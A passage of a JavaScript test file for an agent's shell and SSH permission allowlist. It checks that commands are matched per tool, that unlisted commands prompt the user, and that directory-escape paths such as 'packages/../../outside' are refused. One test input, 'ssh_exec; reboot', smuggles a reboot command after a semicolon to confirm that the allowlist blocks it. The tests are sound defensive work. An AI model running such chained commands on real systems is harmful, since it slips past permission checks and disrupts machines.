  assert.equal(matchesAllowlist('ssh_exec; reboot', ['*', 'echo *'], 'ssh_exec'), false);
  // A colon later in a pattern is just part of the command.
  assert.equal(matchesAllowlist('npm run test:unit', ['npm run test:unit']), true);

  const { prompt, calls } = fakePrompt(['deny']);
  const permissions = createPermissions({
    mode: 'ask',
    allow: ['git status', 'ssh_exec:uptime', 'shell_start:npm run dev*'],
    prompt,
    interactive: true,
  });
  assert.deepEqual(await permissions.check(shellTool, { command: 'git status' }), { allowed: true });
  assert.deepEqual(await permissions.check(sshTool, { command: 'uptime' }), { allowed: true });
  assert.deepEqual(await permissions.check(startTool, { command: 'npm run dev -- --port 3000' }), { allowed: true });
  assert.equal(calls.length, 0);
  assert.equal((await permissions.check(sshTool, { command: 'git status' })).allowed, false);
  assert.equal((await permissions.check(startTool, { command: 'git status' })).allowed, false);
  assert.equal((await permissions.check(shellTool, { command: 'uptime' })).allowed, false);
  assert.equal(calls.length, 3);
});

test('the allowlist applies inside the session directory only', async () => {
  const { prompt, calls } = fakePrompt(['deny']);
  const permissions = createPermissions({ mode: 'ask', allow: ['npm test*'], prompt, interactive: true });
  assert.deepEqual(await permissions.check(shellTool, { command: 'npm test', cwd: 'packages/app' }), { allowed: true });
  assert.deepEqual(await permissions.check(shellTool, { command: 'npm test', cwd: './' }), { allowed: true });
  assert.equal(calls.length, 0);
  for (const cwd of ['/some/other/project', '~/elsewhere', '../sibling', 'packages/../../outside', '$HOME/x']) {
    assert.equal((await permissions.check(shellTool, { command: 'npm test', cwd })).allowed, false, `npm test in ${cwd} must be asked about`);
  }
  assert.equal(calls.length, 5);
});
